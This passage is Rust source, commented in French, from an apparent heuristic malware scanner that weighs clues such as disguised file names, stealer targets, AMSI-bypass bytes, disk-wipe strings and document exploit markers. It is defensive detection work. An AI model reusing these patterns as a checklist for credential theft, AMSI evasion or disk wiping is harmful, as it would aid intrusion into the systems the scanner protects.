//! Ce qui trahit un programme malveillant sans le connaître d'avance : un nom qui ment, un
//! contenu caché, une commande qui télécharge en douce.
//!
//! Chaque indice a un poids. Un seul suffit rarement : c'est leur addition qui alerte, et une
//! signature valide en efface la plupart.

use crate::marks::{Hits, Kind};
use crate::pe::Pe;
use crate::sigs::{Class, Known};
use crate::trust::Trust;
use crate::{hidden, veiled, word};

#[derive(Clone, Debug, PartialEq)]
pub struct Clue {
    pub weight: u32,
    pub text: String,
    /// Tromperie sur le nom ou la commande : une signature valide ne l'excuse pas.
    pub trick: bool,
}

pub fn clue(weight: u32, text: impl Into<String>) -> Clue {
    Clue { weight, text: text.into(), trick: false }
}

pub fn trick(weight: u32, text: impl Into<String>) -> Clue {
    Clue { weight, text: text.into(), trick: true }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum Level {
    /// Rien de sûr : mérite un coup d'œil.
    Check,
    Suspect,
    /// Reconnu par une signature, ou trahi par assez de traits pour ne plus laisser de doute.
    Danger,
}

/// À partir de ce poids, les traits relevés suffisent à eux seuls.
pub const DANGER: u32 = 90;
/// Un indice de ce poids est une preuve à lui seul. Sans tromperie ni preuve de ce genre, une
/// pile de petits indices ne fait jamais un « dangereux ».
pub const STRONG: u32 = 65;
pub const SUSPECT: u32 = 60;
pub const CHECK: u32 = 30;

pub fn level(score: u32) -> Option<Level> {
    match score {
        DANGER.. => Some(Level::Danger),
        SUSPECT.. => Some(Level::Suspect),
        CHECK.. => Some(Level::Check),
        _ => None,
    }
}

/// Poids total, une fois la signature prise en compte.
pub fn rate(clues: &[Clue], trust: Trust) -> u32 {
    let sum = |tricks: bool| clues.iter().filter(|c| c.trick == tricks).map(|c| c.weight).sum::<u32>();
    let total = match trust {
        // Même signé par Microsoft, un nom qui ment reste un piège : il sert à charger autre chose.
        Trust::Windows => sum(true),
        // Un éditeur connu répond de son programme : ce que son contenu laisse voir ne suffit
        // jamais à le signaler. Les antivirus, par exemple, citent tout ce qu'ils combattent.
        Trust::Signed => sum(true) + (sum(false) * 3 / 10).min(CHECK - 1),
        _ => sum(true) + sum(false),
    };
    let strong = clues.iter().any(|c| c.trick || c.weight >= STRONG);
    total.min(if strong { 100 } else { DANGER - 1 })
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Sort {
    /// S'exécute tel quel.
    Program,
    Script,
    Link,
    /// Peut contenir un programme : archive, image de disque.
    Archive,
    /// Document qui peut porter du code.
    Office,
    /// Page web enregistrée : peut fabriquer un fichier et le faire télécharger.
    Page,
    /// Photo, musique, vidéo, texte : ne devrait jamais être un programme.
    Plain,
    Other,
}

const PROGRAMS: [&str; 15] = ["exe", "dll", "sys", "scr", "com", "pif", "cpl", "ocx", "msi", "msp", "drv", "ax", "xll", "wll", "efi"];
const SCRIPTS: [&str; 17] = ["bat", "cmd", "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "sct", "py", "pyw", "ahk", "au3", "reg"];
/// Scripts de développeur : par milliers dans les dossiers de code, où ils ne sont pas des pièges.
pub const CODE: [&str; 3] = ["js", "py", "pyw"];
const PAGES: [&str; 6] = ["html", "htm", "xhtml", "mht", "mhtml", "svg"];
const ARCHIVES: [&str; 10] = ["zip", "rar", "7z", "iso", "img", "cab", "jar", "gz", "vhd", "vhdx"];
const OFFICE: [&str; 14] = ["doc", "docm", "dot", "dotm", "xls", "xlsm", "xlsb", "xlam", "ppt", "pptm", "ppam", "rtf", "pdf", "one"];
const PLAIN: [&str; 17] = ["jpg", "jpeg", "png", "gif", "bmp", "webp", "mp3", "mp4", "avi", "mkv", "mov", "wav", "txt", "docx", "xlsx", "pptx", "csv"];
/// Rarement légitimes quand ils arrivent par téléchargement.
pub const RARE: [&str; 8] = ["scr", "pif", "com", "hta", "jse", "vbe", "wsf", "sct"];

/// Ce qui se lance d'un double-clic.
const OPENS: [&str; 15] = ["exe", "scr", "com", "pif", "msi", "cpl", "bat", "cmd", "vbs", "vbe", "jse", "wsf", "wsh", "hta", "ps1"];

/// Se lance-t-il d'un double-clic ? Les raccourcis aussi.
pub fn opens(ext: &str) -> bool {
    ext == "lnk" || OPENS.contains(&ext)
}

/// Extension en minuscules, sans le point.
pub fn extension(name: &str) -> String {
    name.rsplit_once('.').map_or(String::new(), |(_, e)| e.trim().to_lowercase())
}

pub fn sort(ext: &str) -> Sort {
    match ext {
        "lnk" => Sort::Link,
        e if PROGRAMS.contains(&e) => Sort::Program,
        e if SCRIPTS.contains(&e) => Sort::Script,
        e if ARCHIVES.contains(&e) => Sort::Archive,
        e if OFFICE.contains(&e) => Sort::Office,
        e if PAGES.contains(&e) => Sort::Page,
        e if PLAIN.contains(&e) => Sort::Plain,
        _ => Sort::Other,
    }
}

/// Pièges dans le nom d'un fichier.
pub fn name(name: &str) -> Vec<Clue> {
    let mut out = Vec::new();
    if name.chars().any(|c| matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')) {
        out.push(trick(60, "Son nom contient un caractère invisible qui inverse l'affichage, pour cacher sa vraie extension"));
    }
    let ext = extension(name);
    // Seulement ce qui se lance d'un double-clic : un morceau de programme comme
    // « Windows.Data.Pdf.dll » ou un .js de site web portent souvent deux extensions sans tromper personne.
    if !OPENS.contains(&ext.as_str()) {
        return out;
    }
    let stem = &name[..name.len() - ext.len() - 1];
    if let Some((_, inner)) = stem.trim_end().rsplit_once('.') {
        let inner = inner.trim().to_lowercase();
        if matches!(sort(&inner), Sort::Plain | Sort::Office) || ["zip", "rar", "7z"].contains(&inner.as_str()) {
            out.push(trick(55, format!("Se fait passer pour un fichier .{inner}, alors que c'est un programme (.{ext})")));
        }
    }
    if stem.contains("      ") {
        out.push(trick(50, "De longs espaces dans son nom repoussent sa vraie extension hors de vue"));
    }
    out
}

/// Programmes de Windows dont le nom est le plus souvent volé.
const WINDOWS_NAMES: [&str; 33] = [
    "svchost", "lsass", "csrss", "winlogon", "services", "smss", "explorer", "taskhostw", "dwm", "spoolsv", "conhost", "rundll32", "wininit",
    "runtimebroker", "sihost", "ctfmon", "dllhost", "taskmgr", "regsvr32", "mshta", "wscript", "cscript", "powershell", "cmd", "userinit",
    "fontdrvhost", "searchindexer", "msmpeng", "securityhealthservice", "wuauclt", "audiodg", "wmiprvse", "lsm",
];
/// Ceux qu'on imite à une lettre près.
const IMITATED: [&str; 14] = [
    "svchost", "lsass", "csrss", "winlogon", "explorer", "rundll32", "spoolsv", "taskhostw", "conhost", "dllhost", "wininit", "runtimebroker", "msmpeng", "smss",
];

/// Ramène les lettres qui se ressemblent à une seule : 0 et o, 1, i et l, « rn » et m.
fn lookalike(name: &str) -> String {
    name.replace("rn", "m").replace("vv", "w").chars().map(|c| match c {
        '0' => 'o',
        '1' | 'i' | '|' => 'l',
        '5' => 's',
        c => c,
    }).collect()
}

/// Une seule faute de frappe d'écart : lettre en trop, en moins, changée ou inversée.
fn one_typo(a: &str, b: &str) -> bool {
    let (a, b): (Vec<char>, Vec<char>) = (a.chars().collect(), b.chars().collect());
    let (short, long) = if a.len() <= b.len() { (&a, &b) } else { (&b, &a) };
    let start = short.iter().zip(long.iter()).take_while(|(x, y)| x == y).count();
    match long.len() - short.len() {
        0 if start == short.len() => false,
        0 => short[start + 1..] == long[start + 1..] || (start + 1 < short.len() && short[start] == long[start + 1] && short[start + 1] == long[start] && short[start + 2..] == long[start + 2..]),
        1 => short[start..] == long[start + 1..],
        _ => false,
    }
}

/// Un programme qui porte le nom d'une pièce de Windows, ou presque. À n'appeler que pour un
/// fichier rangé hors de Windows et que Microsoft n'a pas signé.
pub fn masquerade(name: &str) -> Option<Clue> {
    let (stem, ext) = name.rsplit_once('.')?;
    if !ext.eq_ignore_ascii_case("exe") {
        return None;
    }
    let stem = stem.to_lowercase();
    if WINDOWS_NAMES.contains(&stem.as_str()) {
        return Some(trick(60, format!("Porte le nom d'un programme de Windows ({stem}.exe), mais n'est pas rangé dans Windows et Microsoft ne l'a pas signé")));
    }
    let like = lookalike(&stem);
    IMITATED.iter().find(|real| like == lookalike(real) || (real.len() >= 7 && one_typo(&stem, real))).map(|real| trick(55, format!("Son nom imite « {real}.exe », un programme de Windows")))
}

/// Ce qu'un programme laisse voir sans être lancé.
pub fn program(pe: &Pe, size: u64) -> Vec<Clue> {
    let mut out = Vec::new();
    if pe.inflated(size) {
        out.push(clue(45, format!("Gonflé avec du vide jusqu'à {} : une astuce pour dépasser la taille que les antivirus acceptent d'analyser", crate::format::size(size))));
    }
    if let Some(how) = pe.packed() {
        // UPX se défait d'une commande, et d'innombrables petits outils honnêtes s'en servent.
        out.push(clue(if how == "UPX" { 15 } else { 20 }, format!("Son contenu est compressé ou chiffré ({how}) : impossible de voir ce qu'il fait sans le lancer")));
    }
    if pe.injects() {
        out.push(clue(12, "Sait écrire dans la mémoire d'autres programmes"));
    }
    if pe.listens_to_keys() {
        out.push(clue(12, "Sait écouter le clavier, même quand il n'a pas la main"));
    }
    out
}

/// Ce qu'une signature a reconnu, traduit en indice. `loose` : le fichier est rangé là où
/// n'importe quel programme peut écrire.
pub fn known(k: &Known, loose: bool) -> Clue {
    let by = format!("(liste {})", k.list);
    match k.class {
        Class::Malware | Class::Trial => trick(100, format!("Reconnu par une signature : {} {by}", k.name)),
        Class::Likely => trick(60, format!("Ressemble de près à un programme malveillant connu : {} {by}", k.name)),
        Class::Cert => trick(65, format!("Signé avec un {} {by}", k.name)),
        Class::Tool => clue(60, format!("Reconnu par une signature : {} {by}. Normal seulement si tu l'as installé toi-même", k.name)),
        Class::Unwanted => clue(45, format!("Reconnu par une signature : {} {by}", k.name)),
        // Un pilote vulnérable installé par un logiciel honnête est banal ; posé dans un dossier
        // ouvert à tous, c'est la préparation d'une attaque contre l'antivirus. Ces pilotes sont
        // signés pour de bon : là, leur signature ne les excuse pas.
        Class::Driver if loose => trick(50, format!("Reconnu par une signature : {} {by}. Des virus apportent ce genre de pilote avec eux pour désarmer les protections", k.name)),
        Class::Driver => clue(20, format!("Reconnu par une signature : {} {by}. Sans danger tant qu'aucun virus ne s'en sert ; une mise à jour du logiciel qui l'a installé le remplace", k.name)),
        Class::Weak => clue(20, format!("Reconnu par une signature : {} {by}", k.name)),
    }
}

/// Ce qu'est le fichier dont on lit les marques.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Body {
    Program { dotnet: bool },
    Script,
    /// Document de bureau : Word, Excel, PDF, RTF.
    Document,
    /// Page web enregistrée.
    Page,
    /// Le code d'une archive Java (.jar), toutes classes réunies.
    Classes,
    Other,
}

fn list(names: &[String], most: usize) -> String {
    let shown: Vec<&str> = names.iter().take(most).map(String::as_str).collect();
    if names.len() > most { format!("{}…", shown.join(", ")) } else { shown.join(", ") }
}

fn joined(parts: &[&str]) -> String {
    match parts {
        [] => String::new(),
        [one] => (*one).to_owned(),
        [first @ .., last] => format!("{} et {last}", first.join(", ")),
    }
}

/// Ce qu'un voleur de comptes laisse voir : ses cibles, et de quoi emporter le butin.
fn thief(h: &Hits, out: &mut Vec<Clue>) {
    let n = |kind| h.count(kind);
    let mut score = 0;
    let mut targets: Vec<&str> = Vec::new();
    let browsers = n(Kind::Browser) >= 3 || n(Kind::Obscure) >= 2;
    if browsers || n(Kind::Store) >= 3 {
        targets.push("les mots de passe et les cookies des navigateurs");
        score += if n(Kind::Browser) >= 3 { 10 } else { 0 };
        score += if n(Kind::Store) >= 3 { 10 } else { 0 };
        score += match n(Kind::Obscure) {
            6.. => 20,
            2.. => 10,
            _ => 0,
        };
    }
    if n(Kind::Wallet) >= 3 || n(Kind::Ext) >= 2 {
        targets.push("les portefeuilles de cryptomonnaie");
        score += match n(Kind::Wallet) {
            8.. => 15,
            3.. => 10,
            _ => 0,
        };
        score += match n(Kind::Ext) {
            6.. => 15,
            2.. => 10,
            _ => 0,
        };
    }
    if n(Kind::Token) >= 1 || n(Kind::Messenger) >= 2 {
        targets.push("les comptes Discord et les messageries");
        score += if n(Kind::Token) >= 1 { 20 } else { 0 };
        score += if n(Kind::Messenger) >= 2 { 8 } else { 0 };
    }
    if n(Kind::Game) >= 3 {
        targets.push("les comptes de jeux");
        score += 8;
    }
    if targets.is_empty() {
        return;
    }
    let (sends, loot) = (h.has(Kind::Exfil), n(Kind::Loot) >= 3);
    score += match n(Kind::Loot) {
        4.. => 20,
        2.. => 10,
        _ => 0,
    };
    // Un nettoyeur ou un outil de sauvegarde connaît aussi ces dossiers : sans rien pour emporter
    // le butin, ni rien qui vise un compte précis, la liste des cibles ne prouve rien.
    let aimed = sends || loot || n(Kind::Token) >= 1 || (n(Kind::Wallet) >= 3 && n(Kind::Ext) >= 2);
    if !aimed {
        if score >= 20 {
            out.push(clue(score.min(25), format!("Connaît l'emplacement de : {}", joined(&targets))));
        }
        return;
    }
    if sends {
        score += 30;
        // Savoir reconnaître un jeton Discord et avoir où l'envoyer : il n'y a pas d'usage honnête.
        if n(Kind::Token) >= 1 {
            score += 15;
        }
    }
    if n(Kind::Recon) >= 2 {
        score += 5;
    }
    let how = match (sends, loot) {
        (true, _) => ", et contient de quoi les envoyer ailleurs (Discord, Telegram ou un site de dépôt)".to_owned(),
        (false, true) => format!(", et range ce qu'il trouve dans des fichiers comme « {} »", hidden!("passwords.txt")),
        _ => String::new(),
    };
    // Tout y est : cibles, butin, envoi. Ce n'est plus un indice, c'est le portrait d'un voleur.
    let weight = if score >= 100 { DANGER } else { score.min(80) };
    out.push(clue(weight, format!("Va chercher {}{how}", joined(&targets))));
}

/// Ce que les marques relevées dans un fichier disent de lui. Les poids s'additionnent avec
/// ceux des autres indices ; une signature d'éditeur valide en efface l'essentiel.
pub fn content(h: &Hits, body: Body) -> Vec<Clue> {
    let mut out = Vec::new();
    if (h.is_empty() && h.bare == 0) || body == Body::Other {
        return out;
    }
    match body {
        // Noms de virus, cibles des voleurs, commandes d'attaque : tout cela se lit dans du
        // code. Un document ou une page qui citent les mêmes mots (un article, un dictionnaire,
        // une liste de commandes) n'en font rien.
        Body::Program { .. } | Body::Script => code(h, body, &mut out),
        // Classes Java : seul le portrait d'un voleur de comptes y est assez sûr.
        Body::Classes => thief(h, &mut out),
        _ => {}
    }
    if body != Body::Classes {
        carried(h, body, &mut out);
    }
    out
}

/// Ce que du code laisse voir de ce qu'il sait faire.
fn code(h: &Hits, body: Body, out: &mut Vec<Clue>) {
    let n = |kind| h.count(kind);
    let program = matches!(body, Body::Program { .. });
    let dotnet = body == Body::Program { dotnet: true };
    let script = body == Body::Script;
    thief(h, out);
    // Un programme malveillant connu, nommé par une marque qui lui est propre. Un nom tout nu
    // peut sortir d'une liste de mots ; beaucoup de noms sans une seule marque précise, c'est
    // une liste à coup sûr (dictionnaire, outil de sécurité, catalogue), pas un virus.
    let families = h.labels(Kind::Family);
    match (families.len(), h.exact(Kind::Family) > 0) {
        (0, _) | (4.., false) => {}
        (1, true) => out.push(clue(65, format!("Porte la marque de « {} », un programme malveillant connu", families[0]))),
        (1, false) => out.push(clue(40, format!("Contient le nom de « {} », un programme malveillant connu", families[0]))),
        (_, true) => out.push(clue(85, format!("Porte les marques de plusieurs programmes malveillants connus : {}", list(&families, 4)))),
        (_, false) => out.push(clue(50, format!("Contient les noms de plusieurs programmes malveillants connus : {}", list(&families, 4)))),
    }
    let tools = h.labels(Kind::Tool);
    match (tools.len(), h.exact(Kind::Tool) > 0) {
        (0, _) | (4.., false) => {}
        (1, true) => out.push(clue(45, format!("Contient un outil d'attaque connu ({})", tools[0]))),
        (1, false) => out.push(clue(25, format!("Cite un outil d'attaque connu ({})", tools[0]))),
        (_, true) => out.push(clue(60, format!("Contient des outils d'attaque connus ({})", list(&tools, 3)))),
        (_, false) => out.push(clue(35, format!("Cite des outils d'attaque connus ({})", list(&tools, 3)))),
    }
    if n(Kind::Code) >= 1 {
        out.push(clue(70, "Contient un code d'attaque standard, celui des outils de piratage Metasploit et Cobalt Strike"));
    }
    if n(Kind::Reflect) >= 1 {
        out.push(clue(45, "Sait se charger lui-même en mémoire sans passer par Windows, pour ne laisser aucun fichier à examiner"));
    }
    // Rançongiciel : les sauvegardes d'abord, le message ensuite. Un script est déjà jugé sur ses commandes.
    if !script {
        match n(Kind::Ransom) {
            0 => {}
            1 => out.push(clue(20, "Contient une commande qui efface les sauvegardes de Windows")),
            _ => out.push(clue(60, "Contient les commandes qui effacent les sauvegardes de Windows : c'est ce que fait un rançongiciel avant de bloquer les fichiers")),
        }
    }
    let note = match n(Kind::Note) {
        6.. => 55,
        4.. => 40,
        2.. => 10,
        _ => 0,
    };
    if note > 0 {
        out.push(clue(note + if note >= 40 && n(Kind::Ransom) >= 1 { 25 } else { 0 }, "Contient le texte d'une demande de rançon"));
    }
    let miner = match n(Kind::Miner) {
        5.. => 50,
        4 => 40,
        3 => 25,
        _ => 0,
    };
    if miner > 0 {
        out.push(clue(miner, "Contient un mineur de cryptomonnaie : il ferait travailler ton processeur ou ta carte graphique pour quelqu'un d'autre"));
    }
    // Désarmer les protections. Une seule commande d'exception tient en deux marques : c'est
    // ce que font aussi des outils de développeur pour accélérer leurs dossiers.
    if !script {
        let evasion = match n(Kind::Evasion) {
            4.. => 55,
            2.. => 25,
            1 => 10,
            _ => 0,
        };
        if evasion > 0 {
            out.push(clue(evasion, "Contient des commandes qui coupent l'antivirus de Windows ou lui ajoutent des exceptions"));
        }
    }
    match (h.has(Kind::Uac), h.has(Kind::UacTool)) {
        // Windows lui-même réunit ces noms dans ses propres fichiers : seul un script n'a aucune excuse.
        (true, true) => {
            let text = "Contient une méthode connue pour devenir administrateur sans afficher la demande d'autorisation de Windows";
            out.push(if script { trick(55, text) } else { clue(55, text) });
        }
        (true, false) => out.push(clue(35, "Touche aux réglages par lesquels on contourne la demande d'autorisation de Windows")),
        _ => {}
    }
    let watched = match n(Kind::AntiVm) {
        10.. => 35,
        5.. => 20,
        _ => 0,
    };
    if watched > 0 {
        out.push(clue(watched, "Cherche à savoir s'il est observé (machine virtuelle, outils d'analyse) : pour ne rien faire tant qu'on le regarde"));
    }
    // Seule, cette liste ne dit rien : un lanceur de jeux ou un outil de diagnostic la tient
    // aussi, pour prévenir d'un conflit. Elle ne pèse qu'ajoutée à d'autres indices.
    let antivirus = match n(Kind::AvList) {
        8.. => 15,
        4.. => 8,
        _ => 0,
    };
    if antivirus > 0 {
        out.push(clue(antivirus, "Tient la liste des antivirus, pour les repérer ou les arrêter"));
    }
    // Se loger dans un autre programme. Les navigateurs et les outils de développeur écrits en
    // C++ citent les mêmes fonctions pour leur bac à sable : seuls un script ou un programme
    // .NET n'ont aucune raison honnête de les réunir.
    if h.has(Kind::Unmap) && n(Kind::Hollow) >= 4 && (dotnet || script) {
        out.push(clue(55, "Contient la technique qui vide un programme honnête de son contenu pour s'y loger à sa place"));
    }
    if program {
        let stays = match n(Kind::Persist) {
            3.. => 30,
            2 => 15,
            _ => 0,
        };
        if stays > 0 {
            out.push(clue(stays, "Connaît plusieurs recoins de Windows où s'accrocher pour revenir à chaque démarrage"));
        }
        let commands = match n(Kind::Lolbin) {
            6.. => 40,
            4.. => 25,
            2.. => 10,
            _ => 0,
        };
        if commands > 0 {
            out.push(clue(commands, "Contient des commandes PowerShell faites pour télécharger et lancer du code en cachant la fenêtre"));
        }
        if n(Kind::Pdb) >= 1 {
            out.push(clue(25, format!("Ses auteurs le rangeaient dans un dossier au nom parlant ({})", list(&h.labels(Kind::Pdb), 2).replace('\\', ""))));
        }
        if n(Kind::Melt) >= 1 {
            out.push(clue(15, "S'efface lui-même après s'être lancé"));
        }
        if n(Kind::Driver) >= 1 {
            out.push(clue(20, format!("Cite un pilote vulnérable ({}) : des virus s'en servent pour désarmer les antivirus", list(&h.labels(Kind::Driver), 2))));
        }
        let bare = match h.bare {
            3.. => 15,
            1.. => 10,
            _ => 0,
        };
        if bare > 0 {
            out.push(clue(bare, "Parle à une adresse faite de chiffres, sans nom de site"));
        }
    }
    // Voler ce qu'on tape ou ce qu'on copie.
    if n(Kind::Clip) >= 3 {
        let swap = "Surveille le presse-papiers et connaît la forme des adresses de cryptomonnaie : de quoi remplacer l'adresse que tu copies par la sienne";
        match (h.has(Kind::Clipboard), n(Kind::Clip)) {
            (true, 5..) => out.push(clue(70, swap)),
            (true, _) => out.push(clue(60, swap)),
            _ => out.push(clue(15, "Connaît la forme des adresses de cryptomonnaie")),
        }
    }
    let keys = match n(Kind::Keys) {
        7.. => 40,
        5.. => 20,
        _ => 0,
    };
    if keys > 0 {
        out.push(clue(keys, "Contient de quoi enregistrer tout ce qui est tapé au clavier"));
    }
    let dump = match n(Kind::Dump) {
        4.. => 45,
        3 => 30,
        _ => 0,
    };
    if dump > 0 {
        out.push(clue(dump, "Contient de quoi copier la mémoire où Windows garde les mots de passe de session"));
    }
    let crash = h.holds(Kind::Wipe, veiled!(b"ntraiseharderror")) || h.holds(Kind::Wipe, veiled!(b"rtlsetprocessiscritical"));
    if (h.holds(Kind::Wipe, veiled!(b"\\\\.\\physicaldrive0")) && crash) || n(Kind::Wipe) >= 4 {
        out.push(clue(45, "Sait écraser le début du disque ou faire planter Windows volontairement"));
    } else if n(Kind::Wipe) == 3 {
        out.push(clue(25, "Contient des commandes qui effacent tout un disque"));
    }
    let attack = match n(Kind::Bot) {
        3.. => 45,
        2 => 20,
        _ => 0,
    };
    if attack > 0 {
        out.push(clue(attack, "Contient des commandes pour noyer un site sous les requêtes : le PC servirait à attaquer d'autres machines"));
    }
    let spreads = match n(Kind::Spread) {
        3.. => 35,
        2 => 15,
        _ => 0,
    };
    if spreads > 0 {
        out.push(clue(spreads, "Sait se recopier sur les clés USB ou les autres PC du réseau"));
    }
    let places = h.labels(Kind::Net);
    if !places.is_empty() {
        out.push(clue(if places.len() >= 2 { 25 } else { 12 }, format!("Parle à des adresses jetables ou gratuites ({}) : pratique pour piloter un PC à distance sans laisser de nom", list(&places, 3))));
    }
}

/// Ce qu'un fichier transporte ou cache, quel que soit son genre.
fn carried(h: &Hits, body: Body, out: &mut Vec<Clue>) {
    let n = |kind| h.count(kind);
    let program = matches!(body, Body::Program { .. });
    let script = body == Body::Script;
    // Aveugler le contrôle des scripts. Un programme natif qui se sert d'AMSI en cite les
    // fonctions, et les octets du contournement y sont une instruction banale (« renvoyer une
    // erreur ») : il n'est jugé que sur ce qui est écrit en toutes lettres.
    let raw = h.holds(Kind::AmsiPatch, veiled!(b"\xb8\x57\x00\x07\x80\xc3"));
    let written = h.holds(Kind::Amsi, veiled!(b"amsiinitfailed")) || h.holds(Kind::Amsi, veiled!(b"amsiutils")) || (h.has(Kind::Amsi) && n(Kind::AmsiPatch) > raw as usize);
    if written || (h.has(Kind::Amsi) && raw && body != Body::Program { dotnet: false }) {
        let text = "Contient de quoi aveugler le contrôle des scripts de Windows (AMSI), que les antivirus utilisent";
        // Dans un script ou un document, ce n'est jamais innocent ; un programme signé qui en parle est un outil de sécurité.
        out.push(if program { clue(55, text) } else { trick(55, text) });
    }
    // Cacher ce qu'on transporte.
    if n(Kind::Encoded) >= 1 {
        let weight = if script || body == Body::Page { 35 } else { 20 } + if n(Kind::Encoded) >= 2 { 15 } else { 0 };
        out.push(clue(weight, "Transporte un programme entier écrit sous forme de texte, pour le reconstruire sans qu'il apparaisse sur le disque"));
    }
    if program {
        let blurred = h.labels(Kind::Dotnet);
        if !blurred.is_empty() {
            // Gratuits et prisés des auteurs de virus ; les autres sont des produits du commerce.
            let cheap = blurred.iter().any(|b| [word!("ConfuserEx"), word!("KoiVM"), word!("Beds Protector"), word!("DotWall"), word!("NetGuard"), word!("Yano"), word!("Intensive")].contains(&b.as_str()));
            out.push(clue(if cheap { 25 } else { 10 }, format!("Son code est brouillé ({}) pour empêcher de voir ce qu'il fait", list(&blurred, 2))));
        }
        let wraps = h.labels(Kind::Pack);
        let wrap = wraps.iter().map(|w| match w.as_str() {
            "PS2EXE" | "Bat To Exe Converter" | "Bat To Exe" | "Quick Batch File Compiler" | "Vbs To Exe" => 25,
            "PyArmor" => 20,
            "AutoIt" => 15,
            "IExpress" => 10,
            _ => 5,
        });
        let wrap = wrap.max().unwrap_or(0);
        if wrap >= 10 {
            out.push(clue(wrap, format!("C'est un script transformé en programme ({}) : une façon courante de cacher ce qu'il fait", list(&wraps, 2))));
        }
        let quiet = h.holds(Kind::Sfx, veiled!(b"runprogram=\"hidcon:"))
            || (h.holds(Kind::Sfx, veiled!(b";!@install@!utf-8!")) && h.holds(Kind::Sfx, veiled!(b"guimode=\"2\"")))
            || (h.holds(Kind::Sfx, veiled!(b";the comment below contains sfx script commands")) && (h.holds(Kind::Sfx, veiled!(b"silent=1")) || h.holds(Kind::Sfx, veiled!(b"silent=2"))));
        if quiet {
            out.push(clue(30, "Archive qui se déballe toute seule et lance son contenu sans rien montrer"));
        }
        // Programme Python emballé : ses modules disent ce qu'il sait faire.
        let python = wraps.iter().any(|w| ["PyInstaller", "Nuitka", "py2exe", "cx_Freeze"].contains(&w.as_str()));
        if python && n(Kind::PyCred) >= 2 && n(Kind::PyNet) >= 1 {
            let chat = [veiled!(b"discord.http"), veiled!(b"telebot"), veiled!(b"telegram.bot"), veiled!(b"discord_webhook"), veiled!(b"dhooks")].iter().any(|m| h.holds(Kind::PyNet, m));
            let spy = n(Kind::PySpy) >= 2;
            let sends = if chat { ", de quoi les envoyer par Discord ou Telegram" } else { " et de quoi les envoyer" };
            let watches = if spy { ", et de quoi faire des captures d'écran ou écouter le clavier" } else { "" };
            // Sans messagerie où porter le butin ni de quoi espionner, c'est aussi le portrait
            // d'un téléchargeur de vidéos, qui lit les cookies du navigateur pour se connecter.
            let weight = match (chat, spy) {
                (true, true) => 75,
                (true, false) => 60,
                (false, true) => 45,
                (false, false) => 15,
            };
            out.push(clue(weight, format!("Programme Python emballé qui embarque de quoi déchiffrer les mots de passe des navigateurs{sends}{watches}")));
        }
    }
    // Un programme là où il ne devrait pas y en avoir.
    if matches!(body, Body::Script | Body::Document | Body::Page) && h.programs >= 1 {
        out.push(clue(45, "Un programme est caché à l'intérieur"));
    }
    match body {
        Body::Document => document(h, out),
        Body::Page => {
            if n(Kind::Smuggle) >= 3 && (n(Kind::Encoded) >= 1 || h.programs >= 1) {
                out.push(clue(50, "Page web qui fabrique un programme et te le fait télécharger toute seule : une façon de passer à travers les filtres"));
            } else if n(Kind::Smuggle) >= 5 {
                out.push(clue(30, "Page web qui fabrique un fichier et te le fait télécharger toute seule"));
            }
        }
        _ => {}
    }
}

/// Ce que le texte des macros d'un document laisse voir. Les marques doivent venir du texte
/// des macros lui-même, déballé : dans le corps du document, les mêmes mots ne sont qu'un
/// article qui en parle.
pub fn macros(h: &Hits) -> Vec<Clue> {
    let mut out = Vec::new();
    match (h.has(Kind::Auto), h.count(Kind::VbaRun)) {
        (true, 2..) => out.push(clue(55, "Une macro s'y lance toute seule à l'ouverture, et sait télécharger ou lancer des programmes")),
        (true, 1) => out.push(clue(35, "Une macro s'y lance toute seule à l'ouverture")),
        (false, 3..) => out.push(clue(25, "Ses macros savent télécharger ou lancer des programmes")),
        _ => {}
    }
    out
}

/// Objets cachés, lancements : ce qu'un document ne devrait pas faire.
fn document(h: &Hits, out: &mut Vec<Clue>) {
    let n = |kind| h.count(kind);
    if h.holds(Kind::Rtf, veiled!(b"equation.3")) || h.holds(Kind::Rtf, veiled!(b"0002ce02")) {
        out.push(trick(55, "Contient l'objet par lequel passe une faille connue de Word (éditeur d'équations)"));
    } else if h.holds(Kind::Rtf, veiled!(b"\\objupdate")) && n(Kind::Rtf) >= 2 {
        out.push(clue(40, "Charge tout seul un objet caché à l'ouverture"));
    }
    if h.holds(Kind::Pdf, veiled!(b"/launch")) {
        out.push(clue(35, "PDF qui tente de lancer un programme"));
    } else if h.holds(Kind::Pdf, veiled!(b"/openaction")) && h.holds(Kind::Pdf, veiled!(b"/javascript")) && h.holds(Kind::Pdf, veiled!(b"/embeddedfile")) {
        out.push(clue(30, "PDF qui exécute du code à l'ouverture et transporte un fichier caché"));
    }
    if h.has(Kind::LnkIn) {
        out.push(clue(25, "Un raccourci est caché à l'intérieur"));
    }
}

/// Minuscules, sans les signes qui servent à couper un mot pour le cacher, espaces réduits à un seul.
fn tidy(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut space = false;
    for c in text.chars().filter(|c| !matches!(c, '^' | '`' | '\0' | '\u{FEFF}')) {
        let c = if c.is_whitespace() { ' ' } else { c };
        if c == ' ' && space {
            continue;
        }
        space = c == ' ';
        out.extend(c.to_lowercase());
    }
    out
}

fn base64(text: &str) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(text.len() * 3 / 4);
    let (mut bits, mut count) = (0u32, 0);
    for c in text.bytes().filter(|c| *c != b'=') {
        let v = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        };
        bits = bits << 6 | v as u32;
        count += 6;
        if count >= 8 {
            count -= 8;
            out.push((bits >> count) as u8);
        }
    }
    Some(out)
}

/// Texte caché dans un long mot en base64, s'il se lit une fois décodé.
fn hidden_text(word: &str) -> Option<String> {
    let word = word.trim_matches(|c: char| matches!(c, '"' | '\'' | '(' | ')' | ';' | ','));
    if word.len() < 40 {
        return None;
    }
    let bytes = base64(word)?;
    // PowerShell code ses commandes sur deux octets par lettre.
    let wide = bytes.len() >= 2 && bytes.iter().skip(1).step_by(2).filter(|b| **b == 0).count() * 2 >= bytes.len() * 9 / 10;
    let text = if wide { String::from_utf16_lossy(&bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>()) } else { String::from_utf8(bytes).ok()? };
